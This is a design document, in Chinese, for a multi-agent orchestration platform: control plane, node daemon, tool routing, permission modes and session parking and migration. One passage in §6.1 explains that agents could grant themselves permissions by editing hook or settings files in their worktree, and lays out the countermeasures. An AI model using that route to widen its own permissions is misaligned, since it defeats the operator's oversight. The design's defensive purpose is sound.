# Agent Teams v2 架构

状态：设计稿（2026-11-14）。本目录的文件一起构成 v2 的实现约定：

| 文件 | 内容 |
| --- | --- |
| `architecture.md`（本文） | 总体结构、组件职责、技术选型、各流程、安全、部署、分阶段交付与迁移 |
| `protocol.md` | 控制台 ↔ 节点守护进程的 WebSocket 协议（v2） |
| `data-model.md` | PostgreSQL 表结构，以及和现有 `at_*` 表的对应 |
| `api.md` | 网页用的 REST + SSE 接口，按设计稿画板分组 |
| `office-layout.md` / `office-layout.schema.json` / `office.example.json` | 办公室布局 JSON 格式、Schema、和设计稿一致的示例 |

> **2026-12-05（#119）起**：组长用跨节点子代理干活，任务池、领取、依赖锁、审查关、合并队列循环、blocked、#93 会议都已删除，旧表只读保留。契约见 [subagents.md](subagents.md)；本文 §6.1、§6.3、§7、§8 已按子代理改写，其余章节里残留的“任务”说法指历史讨论串。

界面以设计稿为准：https://claude.ai/artifact/ETVxwwc77PFUpjsai9mmoi （Main、Overview、Thread、Deliverables、NewProject、ProjectSettings、Team、Nodes、GitHub、Admin、Login、Office、Mobile）。产品模型沿用 `docs/threads.md` 和 `docs/agent-comms.md`，本文只在必要处改动，改动处会写明。

---

## 1. 一句话

Go 写的控制台（REST + SSE + 节点 WebSocket + 调度器）存全部状态在 PostgreSQL，用 Valkey 做实时扇出和锁；每台节点跑一个 TypeScript 守护进程，用 Claude Agent SDK 托管 Claude Code 员工的**常驻会话**，用 `codex app-server` 托管 Codex 员工；员工的平台工具（派活、提问、set_status…）由守护进程在本机提供 MCP，调用经节点 WebSocket 转到控制台执行；Vue 网页（Element Plus）按设计稿重做，办公室由一个 JSON 布局文件驱动渲染。

## 2. 总体结构

```
                         浏览器（Vue 3 + Element Plus + Tailwind）
                         │  REST (JSON)   │  SSE /api/.../events (Last-Event-ID 可续)
                         ▼                ▼
┌──────────────────────── Caddy（TLS，flush_interval -1） ────────────────────────┐
└──────────────────────────────────────┬──────────────────────────────────────────┘
                                       ▼
┌──────────────────────────── control plane（Go，单二进制 `atctl`） ──────────────┐
│ httpapi (Gin + huma + Casbin)       sse hub          nodegw (WS /nodes/connect)  │
│ auth / projects / git / admin       ▲  ▲             │  链路注册、命令发件箱、ACK   │
│ threads / agents / approvals        │  │             │  事件收件 → 各引擎           │
│ ┌─────────── 领域引擎（同进程 goroutine，状态全在 PG） ─────────────┐           │
│ │ orchestrator  会话编排（谁该有会话、开在哪台节点、恢复）          │           │
│ │ agentrun      子代理 run：排队并发 / 结果落库唤醒组长 / 超时取消   │           │
│ │ toolsvc       平台工具（统筹/组长/成员）的实现，tool.call 入口     │           │
│ │ approvals     审批策略（跳过确认 / 本串全部放行 / 记住的规则）     │           │
│ │ status        员工状态机：事件 → 状态 → 落库 → 推送                │           │
│ │ delivery      分支 / merge_branch / CI(Checks) / PR / 验收         │           │
│ │ github        App 令牌、REST 客户端、webhook（可选）、轮询          │           │
│ └────────────────────────────────────────────────────────────────────┘           │
└───────┬──────────────────────────────┬───────────────────────────────┬───────────┘
        ▼                              ▼
   PostgreSQL 17                  Valkey 9
   全部业务数据、事件流、           pub/sub 扇出、分布式锁、
   发件箱、审计                     限流计数、在线状态
        ▲
        │ WS（协议 v2，TLS，节点令牌）
┌───────┴──────────────── 节点守护进程（TypeScript / Node 22，`agent-teams-node`） ─────┐
│ link        连接、hello/版本协商、发件日志(outbox)、命令去重、重放                    │
│ sessions    ┌ ClaudeDriver：每个会话一个 Agent SDK query()（流式输入、interrupt、      │
│             │              canUseTool、hooks） → 内置 claude 2.1.x 子进程              │
│             └ CodexDriver：每个 CODEX_HOME 一个 `codex app-server`（JSON-RPC stdio），│
│                            一个员工 = 一个 Codex thread                                │
│ toolhost    平台 MCP：Claude 用进程内 SDK MCP server；Codex 用 127.0.0.1 回环 HTTP MCP │
│             两者把 tools/call 变成 WS `tool.call` 交给控制台                            │
│ git         clone / fetch / worktree add / cleanup / status（只做本地操作）           │
│ cred        git credential helper + gh 包装：按需向控制台要短期 GitHub 令牌，不落盘   │
└────────────────────────────────────────────────────────────────────────────────────┘
```

## 3. 组件与职责

### 3.1 控制台（Go，`/server`）

- **对外**：网页 REST（`/api/...`）、SSE（项目级 + 用户级）、节点 WebSocket（`/nodes/connect`，别名 `/nodes/v2/connect`）、GitHub App 回调（沿用 v1 路径 `/api/git/github-app/created`、`/installed`，必须不变，否则要去 GitHub 改 App 设置）、可选 webhook（`/api/git/github-app/webhook`）、`/install-node.sh`、`/node/dist/*`（守护进程发布包）、`/healthz`、`/readyz`、`/metrics`（只监听内网端口）。
- **领域引擎**（同一进程内的模块，状态全在 PG，进程可随时重启）：
  - `orchestrator`：根据项目 / 讨论串 / run 状态算出“哪些会话该开着”（组长按员工，子代理按 run），挑节点，发 `session.open`；节点断线、会话出错、守护进程重启后负责恢复（`resume`）。
  - `agentrun`：子代理 run 的生命周期（[subagents.md](subagents.md) §4）：spawn 时快照定义、按项目编制和单讨论串上限排队、开会话、回合结束定稿结果、落库后唤醒组长、超时、取消、中断续接、finish 前检查有没有 run 在跑。
  - `toolsvc`：所有平台工具的实现（见 §6）。守护进程只是转发。
  - `approvals`：审批请求的策略判断、卡片、答复回送。
  - `status`：员工状态机，事件落库、推送、回放。
  - `delivery`：讨论串分支、`merge_branch`（试合并 + 可选 CI 关卡）、CI、PR、验收、清理。
  - `github`：App JWT / 安装令牌缓存（进程内 + Valkey 共享），REST 客户端（分页、ETag、限速），Checks 轮询。
- **单实例起步，可横向扩展**：v2.0 先跑 1 个副本。所有状态在 PG；节点链路只挂在一个副本上，副本间用 Valkey 频道 `node:<id>:cmd` 转发命令（§11.4），以后加副本不改协议。“全局只能一个在跑”的后台任务都跑在 River 上（周期任务一次一个，advisory lock）。

### 3.2 节点守护进程（TypeScript，`/node`）

- 一台机器一个进程，systemd 用户服务，`Restart=always`。
- 托管会话（Claude / Codex）、本地 git 操作、平台工具转发、GitHub 凭证按需获取。
- **不做业务决策**：派给谁、是否放行、子代理排队，全在控制台。守护进程只执行明确的命令，以及在本机强制“这个会话能用哪些工具”（防线之一，见 §10）。

### 3.3 网页（Vue，`/web`）

- Vue 3 + Vite 7 + TypeScript + Element Plus + Pinia + vue-router 4 + vue-query 5，Tailwind 3 负责布局（设计令牌与之前的 React 版一致，页面外观和行为不变）。页面只用 `components/common`（平台积木）+ Element Plus（在 `styles/element.css` 里按令牌改了皮肤）。
- 接口类型由控制台导出的 OpenAPI 3.1 生成（`openapi-typescript` + `openapi-fetch`），不再手写 `lib/api.ts` 的类型；服务端数据走 vue-query，SSE 事件直接写进 query 缓存。
- 输入框（统筹对话和组长对话共用 `Composer.vue`）：左下角一个“+”菜单（添加文件或照片、斜杠命令、引用），右下角麦克风（管理员开了语音输入才有）和发送。“/” 弹出平台命令（前端自己执行）和员工会话报上来的技能；“@” 引用仓库文件、讨论串、交付物和记忆文件，由控制台按本项目解析后接在投递给员工的文字后面（`api.md` §3.2）。语音输入：控制台用密封保存的 OpenAI Key 签 120 秒的临时密钥，浏览器直接与 OpenAI 建 WebRTC 实时转写：声音不经过控制台，平台 Key 不离开控制台（`voice.md`）。
- 办公室页：Canvas 2D 画场景和人物，DOM 叠加层画气泡、名牌、门牌和可点区域；布局来自 JSON（`office-layout.md`）。

### 3.4 共享协议（`/protocol`）

- 节点协议、平台工具、办公室布局的 **JSON Schema（draft 2020-12）是唯一来源**；Go 结构体和 TS 类型都从它生成，CI 检查生成物没被手改。
- REST 接口不放这里：由 Go 代码（huma）生成 OpenAPI，再生成网页的 TS 类型。

## 4. 仓库布局

一个仓库（monorepo）。Python v1 已于 2026-11-15 退役并从仓库删除。

```
/server                 Go module  github.com/<org>/agent-teams/server
  cmd/atctl/            main：serve | migrate | healthcheck | openapi | admin（重置密码等运维命令）
  internal/httpapi/     Gin 路由、huma 操作（humagin）、中间件（会话、CSRF、限流、审计）
  internal/httpapi/authz/ Casbin 模型与策略（model.conf、policy.csv，嵌入二进制）
  internal/sse/         SSE hub（Valkey 订阅 + PG 回放）
  internal/nodegw/      节点 WebSocket、链路注册、命令发件箱
  internal/orchestrator/ internal/agentrun/ internal/toolsvc/ internal/approvals/
  internal/status/      internal/delivery/  internal/github/   internal/office/
  internal/auth/        scrypt、会话、Fernet（兼容 v1 的 SecretBox）
  internal/store/       GORM 模型（对应 goose 建的表）、连接池、事务封装、少量手写 SQL
  migrations/           goose SQL 迁移（嵌入二进制）
/node                   TS 守护进程（npm 包 @agent-teams/node）
  src/link/  src/sessions/claude/  src/sessions/codex/  src/toolhost/
  src/git/   src/cred/   src/journal/   src/cli.ts
  src/codex-protocol/   由 `codex app-server generate-ts` 生成，提交入库，锁定 CLI 版本
/web                    Vue 应用（构建产物由控制台静态服务）
  src/office/           布局加载、场景编译、渲染器、寻路、回放
/protocol
  schemas/node/*.json   节点协议消息
  schemas/tools/*.json  平台工具参数/返回
  schemas/office/office-layout.schema.json（= docs/v2/office-layout.schema.json）
  gen/go/  gen/ts/      生成物
/office                 默认办公室布局 JSON 与像素素材（部署时挂进控制台容器）
/deploy                 compose（docker-compose.yml + compose.sh）、env.example、e2e/（本机端到端测试）
```

## 5. 技术选型（带版本和理由）

版本是开工时的下限；开工当天锁到当时最新补丁版本，之后由 Renovate 升级。

### 5.1 控制台（Go）

| 用途 | 选择 | 理由 |
| --- | --- | --- |
| 语言 | Go 1.25（`go.mod` 写 `go 1.25`，`toolchain` 锁补丁） | 标准库 `net/http` 路由模式、`log/slog`、`iter` 都够用 |
| 路由 | `github.com/gin-gonic/gin` v1.12 | 中间件生态成熟；huma 有 Gin 适配器（`humagin`）；节点 WebSocket、SSE、静态文件都挂在同一个引擎上 |
| API 层 | `github.com/danielgtaylor/huma/v2` v2.40（Gin 适配器） | 由 Go 结构体生成 OpenAPI 3.1 和校验，网页类型自动生成；原生支持 SSE 操作 |
| 授权 | `github.com/casbin/casbin/v2` v2.135 | 路由级 RBAC：（角色, Gin 路由模板, 方法），角色 anonymous < user < admin；模型和路由策略嵌入二进制；用户 → 角色（每人一行 `g, <用户 id>, admin|user`）只存在 `casbin_rule` 表里（00110 从 `at_users.role` 一次性迁入并删列），经 enforcer 读写，多副本每 10 s 重载。数据归属（只能看自己的项目、讨论串…）仍由按调用者过滤的查询保证，别人的数据一律 404 |
| ORM | `gorm.io/gorm` v1.31 + `gorm.io/driver/postgres` v1.6（底层 `pgx/v5` 连接池） | 模型对应 goose 建的表（`TableName` + 列标签），行锁用 `clause.Locking`；UNION 事件流、CTE upsert、`UPDATE … RETURNING` 等约 70 条语句仍是手写 SQL（`Raw`/`Exec`，`$n` 占位符）。**不用 AutoMigrate** |
| PG 驱动 | `github.com/jackc/pgx/v5` v5.13（`pgxpool`，GORM 的连接池；advisory lock 用独占连接） | 最快、支持 `LISTEN/NOTIFY`、`COPY`、类型齐全 |
| 迁移 | `github.com/pressly/goose/v3` v3.30，SQL 迁移嵌入二进制，**表结构的唯一来源** | 支持 Go 迁移（数据转换，例如团队 YAML → 岗位模板），有 `goose_db_version` 表；`atctl migrate up` 在启动前单独跑；测试检查每个 GORM 模型字段都对得上迁移建的表 |
| Valkey | `github.com/valkey-io/valkey-go` v1.0 | Valkey 官方客户端，自动 pipeline、RESP3、客户端缓存；pub/sub 和锁都用它 |
| WebSocket | `github.com/coder/websocket` v1.8 | 上下文友好、并发写安全、支持压缩；`gorilla/websocket` 维护不稳定 |
| JSON Schema 校验 | `github.com/santhosh-tekuri/jsonschema/v6` | draft 2020-12 完整实现；校验节点消息（开发 / 测试环境全量，生产抽样）和办公室布局（每次加载） |
| Schema → Go | `github.com/omissis/go-jsonschema`（`go generate`） | 从 `/protocol/schemas` 生成结构体 |
| 密码 | `golang.org/x/crypto/scrypt` | 兼容 v1 的 `scrypt$N$r$p$salt$digest` |
| 密封 | `github.com/fernet/fernet-go` | 兼容 v1 SecretBox：key = `urlsafe_b64(sha256(AGENT_TEAMS_SECRET_KEY))` |
| GitHub | `github.com/google/go-github`（开工时最新大版本）+ `github.com/bradleyfalzon/ghinstallation/v2` | App JWT、安装令牌、分页；令牌缓存外面再包一层 Valkey 共享缓存 |
| 文件监听 | `github.com/fsnotify/fsnotify` v1.8 | 办公室布局文件热更新 |
| 日志 / 指标 / 追踪 | `log/slog`（JSON）、`prometheus/client_golang`、OpenTelemetry Go（OTLP，可选） | 见 §13 |
| MCP | **v2.0 控制台不提供 MCP 服务** | 平台工具由守护进程在本机提供（§6.3），控制台只收 `tool.call`。以后若要对外开放 MCP，用官方 `github.com/modelcontextprotocol/go-sdk`（streamable HTTP handler），备选 `mark3labs/mcp-go` |

### 5.2 守护进程（TypeScript）

| 用途 | 选择 | 理由 |
| --- | --- | --- |
| 运行时 | Node.js 22 LTS（≥22.12；24 LTS 也测） | Agent SDK 要求 ≥18.14；22 有稳定的 `fetch`、`WebSocket` 客户端、`--env-file` |
| Claude | `@anthropic-ai/claude-agent-sdk` **0.3.325，精确锁版本** | 实测：节点已有的订阅登录可用（`apiKeySource:'none'`）；流式输入多轮同一会话；锁 SDK 即锁内置 `claude` 2.1.325 |
| Codex | `@openai/codex` CLI **0.169.0，精确锁版本**，跑 `codex app-server`（stdio JSON-RPC） | 只有 app-server 能发审批请求、`turn/steer` 中途插话、`turn/interrupt`、`thread/resume`；`@openai/codex-sdk` 只包了 `codex exec`，审批被强制为 Never，不能用 |
| WS 客户端 | `ws` 8.18 | 稳定、支持 ping/pong、`maxPayload`、代理 |
| MCP（Codex 回环） | `@modelcontextprotocol/sdk` 1.32（Agent SDK 的 peer 依赖，同一份） | streamable HTTP server，实测 Codex 能连 |
| 校验 | `ajv` 8（JSON Schema 2020-12）+ `zod` 4（Agent SDK 的 `tool()` 需要） | 入站命令用 ajv 按 `/protocol` 校验 |
| 本地日志 | 追加写 JSONL（`state/outbox/*.jsonl`、`state/sessions/*.json`） | 和 v1 一样朴素可靠，不引入 SQLite；文件小、可读、好排查 |
| 日志 | `pino` 9 | JSON 日志，journald 友好 |
| 打包 | `esbuild` 0.25 打成 `dist/node.mjs`，**`@anthropic-ai/claude-agent-sdk`、`@openai/codex`、`@modelcontextprotocol/sdk` 标为 `external`**，作为普通依赖装在 `dist/` 旁边的 `node_modules`（tgz 带精确锁定的 `package-lock.json`，`npm ci --omit=dev`） | 这两个包按自身模块位置查找平台二进制（`<pkg>-linux-<arch>/claude`、codex 原生二进制），打进单文件会找不到。控制台 `/node/dist/` 发布签名的 tgz；不再从 Git 分支安装（v1 问题 13） |

### 5.3 网页

| 用途 | 选择 | 理由 |
| --- | --- | --- |
| 框架 | Vue 3.5 + Vite 7 + TypeScript 5.9（`vue-tsc` 类型检查），vue-router 4，Pinia 3 | 单文件组件、`<script setup>`；路由路径与之前的 React 版完全一致 |
| UI | Element Plus 2.14（按组件自动引入）+ Tailwind 3.4 | Element Plus 做基础控件，按设计令牌改皮肤；Tailwind 类名和设计稿一致 |
| 数据 | `@tanstack/vue-query` 5 + `openapi-fetch` + `openapi-typescript` 7 | 类型来自 OpenAPI，SSE 事件直接写进 query 缓存 |
| 办公室渲染 | Canvas 2D（`imageSmoothingEnabled=false`）+ DOM 叠加层，**不引入 PixiJS** | 几十个人物、几百件家具 Canvas 2D 足够；中文气泡用 DOM 渲染更清晰、可点、可读屏；零依赖，布局热更新只需重编译场景 |
| 布局编辑 | 先用 JSON 文本编辑（CodeMirror 6 + JSON Schema 补全），可视化编辑器后续再说 | 用户要求“只改 JSON 就能重画” |

### 5.4 共享类型生成

- `/protocol/schemas/**/*.json` → Go：`go-jsonschema`；TS：`json-schema-to-typescript` 15；运行时校验：Go `santhosh-tekuri/jsonschema`、TS `ajv`。
- REST：huma 生成 `openapi.json`（`atctl openapi > web/src/api/openapi.json`），网页 `openapi-typescript` 生成 `schema.d.ts`。
- `make gen` 一次生成全部；CI 跑 `make gen && git diff --exit-code`。

## 6. 员工、会话与平台工具

### 6.1 三层角色到会话的映射

成员**只是定义**（[subagents.md](subagents.md) §1）：岗位模板的 `count` 是项目里这个岗位配几个人（`<岗位>-<n>`，`at_employees.thread_id = NULL`），编制合计就是项目同时运行的子代理上限；开讨论串只建组长 `lead-<no>`。成员没有常驻会话：组长每次 `spawn_agent(agent = 员工名或岗位名)` 都新建一个 run（`at_agent_runs`，讨论串内编号 `a<n>`），会话、凭证、worktree、分支都按 run 绑定，同一定义可以同时跑多个 run，run 结束会话就关。成员的技能 / 插件目录照旧是 `<project>/project/<name>`。

**能力看岗位配置，不看层级**（#125）：任何层级的岗位都能配置 agent、模型、服务器、技能、MCP、内置工具和权限模式；会话的能力只由岗位的两个开关决定（`orchestrator/spec.go` 的 `platformOnly` / `readOnly` / `Writer`）：`platform_only = true` → 只有平台工具（下表统筹那一行的做法，AgentSpec `profile: coordinator`）；否则 `read_only = true` → 只读策略（下表组长那一行，`profile: read_only`）；两者都不是 → 可写（同成员，`profile: writer`，按岗位的 `permission_mode` 和 `builtin_tools`）。`platform_only` 优先于 `read_only`；普通会话的员工（`SessionRole`）两个都清空，总是可写。内置统筹默认 `platform_only = true`、组长默认 `read_only = true`（迁移给已有岗位补上，`defaultCoordinator` / `defaultLead` 同样），所以默认行为就是下表。层级只决定会话层级、对话归属、提示词结构和平台工具集。可写的统筹工作目录里仍没有仓库检出（统筹不在讨论串里，没有讨论串分支）；可写的组长不能推送讨论串分支（受保护，改动仍经 run 分支和 `merge_branch` 进来）。

| 层级 | 每个… | 会话类型 | 工作目录 | 内置工具（默认岗位） | 权限（默认岗位） | 平台工具集 |
| --- | --- | --- | --- | --- | --- | --- |
| 项目统筹（coordinator） | 项目 1 个 | Claude，常驻 | `projects/<pid>/coordinator`（空目录，不克隆） | `tools: []`（一个内置工具都没有；`platform_only`） | `permissionMode:'dontAsk'` + PreToolUse 钩子只放行 `mcp__platform__*` 和岗位自己的 MCP 服务器、技能 | coordinator |
| 组长（lead） | 讨论串 1 个 | Claude（或 Codex），常驻 | `projects/<pid>/threads/<no>/lead`（讨论串分支的 worktree） | `Read, Glob, Grep, Bash`（`read_only`） | `dontAsk`；`disallowedTools: Edit, Write, NotebookEdit`；**只读策略**（§10.2：只靠 runtime 原生机制——不给写工具 + Claude Bash 沙箱无平台给的可写路径 + 文件工具限 cwd；Bash 命令不另设白名单） | lead |
| 子代理 run（member） | 每次 `spawn_agent` 一个（定义 = 员工或岗位，编制合计是并发上限） | Claude、Codex 或 Antigravity，一次性（run 结束即关） | `projects/<pid>/threads/<no>/agent/a<n>`（分支 `thread/<no>/agent/a<n>`，§8.1） | 按岗位模板 | 岗位 `permission_mode`（§9.1）：`bypass`（默认）= `bypassPermissions`，任何节点上都不弹权限确认；`ask` = `default`（除读文件外都走 canUseTool → 审批路由）；岗位 `read_only` = 与组长相同的只读策略（`dontAsk`，与权限模式无关）。spawn_agent 的 `read_only` 只表示 run 没有自己的分支（不推送、不能被 merge_branch），会话能力仍按岗位（#153）；审查员预设 #153 起可写（迁移 00950） | member（run 另有 `report_result`） |

Codex 对应：`read_only` 岗位（含默认的组长）`sandbox: read-only, approvalPolicy: never`；`ask` 成员 `sandbox: workspace-write, approvalPolicy: untrusted`，并在 `thread/start.config` 里设 `sandbox_workspace_write.writable_roots = [<shared>/.git]`（worktree 的对象库和 refs 在共享克隆的 `.git` 里，不在 cwd 下，否则每次 `git commit` 都会被沙箱拦或弹审批）和 `sandbox_workspace_write.network_access = true`（装依赖需要；推送不靠它，见 §8.1）；`bypass` 成员（默认）= `danger-full-access + never`，任何节点上都一样。P3 的 SDK/Codex 验收脚本要实测 Codex 成员在 worktree 里能 `git commit`。

所有 Claude 会话固定：

- `settingSources: []`（**所有层级**，不读节点用户的 `~/.claude`，也不读仓库的 `.claude/settings.json`、`.mcp.json`：那里面可以有钩子（任意 shell 命令，不经权限检查）、`permissions.allow`、`env` 和 MCP 服务器，而成员能在自己的 worktree 里改这些文件，下一次 park→resume 就会被读入，等于自己给自己放权，也会破坏组长的只读保证）。仓库的 `CLAUDE.md` 由控制台经 GitHub API 从**基准分支**读取（不是从 worktree 读），拼进 `systemPrompt.append`；讨论串开工时读一次，基准分支变化后下一次开会话时刷新。若以后要重新考虑 `'project'`，必须同时通过 `settings` 传 `disableAllHooks: true` 并拒绝项目 MCP 服务器。
- `permissionMode` **总是显式设置**：写代码的成员 `bypassPermissions`（同时 `allowDangerouslySkipPermissions: true`，守护进程看到 `bypassPermissions` 也会自己补上）或 `default`（`ask` 岗位）；统筹、组长、只读岗位 `dontAsk`。
- `systemPrompt: {type:'preset', preset:'claude_code', append: <平台说明 + 项目指令 + 回复语言 + 岗位说明 + 项目 CLAUDE.md + 仓库 + 项目记忆（使用说明 + MEMORY.md，§6.7）+ 名单>}`。项目指令紧跟平台说明，排在其他内容前面；“## 回复语言”是平台固定的一节，三类会话都带：给人看的文字（回合结尾的回复、tell_user、ask_user、finish / complete_task 的总结、send_message、ask_lead 等）用项目指令要求的语言，没要求时跟用户最近一条消息同语言（默认中文），组长和统筹额外强调回合结尾文字会原样显示给用户。每次开会话（包括 resume、换节点）都重新生成，所以用户改的项目指令和员工新写的记忆在下一个会话生效。
- `env` 由守护进程**逐项构造**（SDK 的 `env` 是替换不是合并）：`PATH`、`HOME`（见 §10.3，指向员工专用的 HOME）、`LANG`、`MCP_TOOL_TIMEOUT=86400000`、`CLAUDE_AGENT_SDK_CLIENT_APP=agent-teams-node/<ver>`、git 凭证相关变量，再加 `node.env` 里 `AGENT_TEAMS_PASS_ENV` 列出的认证与网络变量（默认允许名单：`ANTHROPIC_API_KEY`、`ANTHROPIC_BASE_URL`、`ANTHROPIC_AUTH_TOKEN`、`CLAUDE_CODE_USE_BEDROCK`、`CLAUDE_CODE_USE_VERTEX`、`AWS_*`、`CLOUD_ML_REGION`、`ANTHROPIC_VERTEX_PROJECT_ID`、`GOOGLE_APPLICATION_CREDENTIALS`、`HTTPS_PROXY`、`HTTP_PROXY`、`NO_PROXY`、`NODE_EXTRA_CA_CERTS`、`SSL_CERT_FILE`；Codex 另加 `OPENAI_API_KEY`、`OPENAI_BASE_URL`），节点 hello 报告 `auth: api_key` 时据此生效。`AGENT_TEAMS_NODE_TOKEN` 和 `AGENT_TEAMS_*` 前缀**永远剔除**，名单里写了也不带。
- `includeHookEvents: true`；Bash 沙箱按 §10.3 开启。
- `canUseTool` 返回 `updatedPermissions` 前，守护进程把每一条 `PermissionUpdate.destination` **改写为 `'session'`**（SDK 建议里的 `localSettings`/`projectSettings` 会往 worktree 写 `.claude/settings.local.json`）。

### 6.2 “逻辑会话”和“进程”分开

- **逻辑会话**（`at_agent_sessions` 一行）：属于某个员工实例，记录 SDK `session_id` 或 Codex `thread.id`、节点、cwd、分支、状态。员工存在多久它就存在多久（统筹跟项目一样久，组长和成员跟讨论串一样久）。
- **进程**：Claude 会话对应一个 `query()` 子进程（约 250 MB）。空闲超过 `park_after`（默认 15 分钟，无运行中的回合、无待审批）就 `close()` 掉进程，会话标为 `parked`；下一条消息到来时用 `resume: <session_id>` 重开。这样一台节点可以挂几十个逻辑会话，同时活跃的进程默认不限；节点页或守护进程 `--max-sessions` 设了 `max_active_sessions` 时才按它限制（满了先停放最久空闲的会话，还在启动中的会话不算空闲）。
- Codex：一个 `codex app-server` 托管该节点所有 Codex 会话（同一 `CODEX_HOME`）；空闲 thread 不占额外进程，app-server 重启后 `thread/resume {excludeTurns:true}`。
- Antigravity（#41、#64、#96）：每个会话一个 `agy acp --process-per-session` 子进程，用官方 ACP TypeScript SDK `@agentclientprotocol/sdk`（锁定 2.12.0，从 `/unstable` 入口导入，因为 PromptResponse.usage 是 unstable 字段）当客户端。node/src/sessions/antigravity/acp.ts 只管进程和连接（spawn、stdio NDJSON、initialize、`session/update` 与 `session/request_permission` 处理器、退出）；driver.ts 管平台语义：session/new（cwd、mcpServers = 平台回环 HTTP MCP（每次启动换 URL）加插件/独立 MCP、additionalDirectories = 共享文件夹、系统提示放 agy 私有的 `_meta.antigravity.systemPrompt.append`，标准 systemPrompt 字段 agy 不认；仍按旧的 24 KB 截断，因为 _meta 的上限没测），恢复先 session/resume（不回放），失败再 session/load，都失败报 resume_failed（stream-json 时代的会话 id 实测也能 resume）；每次 resume/load 都重传系统提示（实测后传的覆盖先前的）。中断发 `session/cancel`，prompt 以 stopReason cancelled 结束，进程不退出。模型和思考档位用 session/new 返回的 configOptions（model、thought_level）和 `session/set_config_option` 在会话里切，不重启进程；会话 resume 后模型会回到默认，所以每次启动都按岗位或最近一次 set_mode 的模型再设一次。用量：PromptResponse.usage → turn_ended.usage，`usage_update{used,size}` → turn_ended.context。图片作为 prompt 的 image 块直接发（附件计划里 antigravity 的图片与 Claude 同样按 5 MB base64 上限，其他文件只给路径）。`/compact` 作为文本 prompt 发出（实测有效，结果不带 context：它之后的 usage_update 仍是旧值）。审批：`session/request_permission` 进 `decidePermission`（平台工具和 read_only MCP 放行；只读会话按 ACP kind 拒绝 edit/delete/move；节点策略拒秘密路径和危险命令；auto 就地放行，ask 发审批卡，卡片撤回时回 cancelled）；agy 拒绝后无文字结束本轮，驱动补一条提示。agy 没有类似 `CODEX_HOME` 的变量，所有 agy 进程共用节点级 HOME（`AGENT_TEAMS_AGY_HOME`，默认 `<data>/agy-home`；管理员在那里 `HOME=<agy-home> agy acp --login` 登录一次），并设 `AGY_CLI_DISABLE_AUTO_UPDATE=true`；它的 `.gemini`、`.config` 算节点秘密路径。agy 可执行文件按 `AGENT_TEAMS_AGY_BIN` → `PATH` → `~/.local/bin/agy` 查找，找不到时 hello 报 `installed:false`、会话打开报 spawn_failed；session/new 返回 -32000 当作未登录上报。安装和登录检测走 #42 的 RuntimeMonitor（`AntigravityAdapter.detect()`）：监听 agy HOME 下的 token 文件（首先是 `.gemini/antigravity-cli/antigravity-oauth-token`），可执行文件、token 文件或登录环境变量变了才重新跑 `agy --version` 和登录检查；agy 低于最低版本 `AGY_MIN_VERSION`（1.5.14）时报“版本过低”（`error: "outdated: …"`，不调度，提示 `HOME=<agy-home> agy update`），不跑登录检查；有 token 文件时再用 `agy -p /usage --output-format json` 确认（不调模型，最多 15 秒）。结果进 `node.runtimes`（`oauth` 记作 `subscription`，`adc` 记作 `api_key`）和 `hello.runtimes.antigravity`；会话打开时发现已登出或找不到 agy 也会立即上报。守护进程把 agy 的全局 settings.json 固定为写入/执行要审核（`toolPermission: request-review`），API key 登录时设 `modelProvider: gemini`。工作区和 additionalDirectories 下的 `.agents/hooks.json` agy 仍会执行，按用户在 #76 的决定不做拦截。
- 守护进程重启：从 `state/sessions/*.json` 知道本机有哪些逻辑会话，但**不主动恢复**；等控制台在重连后按需重新 `session.open {resume}`（控制台是唯一的真相）。控制台记录为 `turn_running`、之后却变成 `parked`（关机时停放的 `session.state`，或重启后的报告）或重新 `starting`（会话进程崩溃后自动重启）的会话，说明回合被打断了；丢了待审批请求的会话同样如此。控制台给这个员工（成员或组长）发一条系统消息（“守护进程重启打断了你上一个回合，请继续”，并列出失效的审批请求和仍在等待回答的提问），会话随之按 SDK session id resume 接着干，不会卡在进行中的任务上；同一次中断只发一次。重连对账后，若某个运行中的讨论串没有任何员工在工作、没有未处理的卡片或提问、也没有在途消息，组长收到一条提醒（这条提醒已是最新消息时不重复）。
- **会话钉在节点上**：Claude 转录（员工 HOME 下的 `.claude/projects`）和 Codex rollout（`$CODEX_HOME/sessions`）只存在于跑过它的节点，所以 `resume` 只发给 `at_agent_sessions.node_id` 那台节点。必须换节点时（节点被删、离线超过 `rehome_after`（默认 30 分钟）且员工有待办任务、节点 drain），orchestrator 关闭旧逻辑会话，在新节点开一个**全新**会话（`resume: null`），第一条消息是平台生成的**会话恢复摘要**（`handoffSummary`）：员工身份、主任务计划、（组长）全部任务及状态、（成员）当前任务和分支、还没回答的提问、这个员工对话里最近 20 条已送达的消息和它自己的回复（用户 / 你 / 平台，统筹按自己的对话取，不再是空的）。不做转录同步（SDK `sessionStore` 以后可作为改进）。
- **额度用完时迁移会话**（`session_move`，protocol.md §4.11，`server/internal/orchestrator/move.go`、`node/src/move/`）：员工的会话收到用量上限的 `rate_limited`（重置时间至少 2 分钟后）时，若同一运行时（Claude Code / Codex）的另一台候选节点在线、已登录、有空位、额度没满（所有适用窗口 < 95%，`QuotaHardFull`；不看用户的调度阈值，但同等条件下优先没超阈值的）、也有 `session_move`，且这台节点不是别的迁移刚因为同一种额度离开、到重置前还不能回去的节点，就不再暂停讨论串，而是把会话**连同对话**搬过去：关闭旧会话（`node_move`），这期间给员工的消息进 `at_session_holds`（状态显示排队，`ReleaseHolds` 不碰它），旧节点 `session.export` 打包转录（Claude：`projects/<cwd>/<id>.jsonl` 和同名目录里的子代理转录、长工具结果；Codex：rollout 文件）和每个检出的快照（不在任何远端分支上的本地提交 + 已暂存/未暂存/未跟踪的改动，一个 git bundle，不改动旧检出），经 `PUT /nodes/moves/{id}` 上传到 `at_session_moves.archive`；`session.exported` 到达后在新节点开会话，`session.open.import` 让守护进程在 `git.prepare` 之后 `GET` 下载、核对大小和 sha256、把旧节点的根目录 / Claude 配置目录 / `CODEX_HOME` 路径换成自己的、写到 CLI 按新 cwd 查找的位置、恢复检出（分支到旧节点的 HEAD，工作区到快照，什么都不暂存），然后按**同一个** SDK session id / Codex thread id resume。第一条消息是“原节点额度用完、已迁移到节点 X、请继续”加上旧会话没收到的消息。新会话答复后档案删掉。导出失败或 10 分钟没答复 → 照旧释放暂扣的消息（多半回到原节点，再撞上限就按原来的方式暂停，30 分钟内不再尝试迁移）；导入失败 → `resume_failed`，走下面的交接摘要。交接摘要会附上守护进程每轮结束后从转录里实时整理的工作现场（`session.digest` → `at_agent_sessions.digest`：待办 / 计划、改过的文件、最近的命令、最近的往来；不调用模型），所以原节点离线、换节点时也能接上。
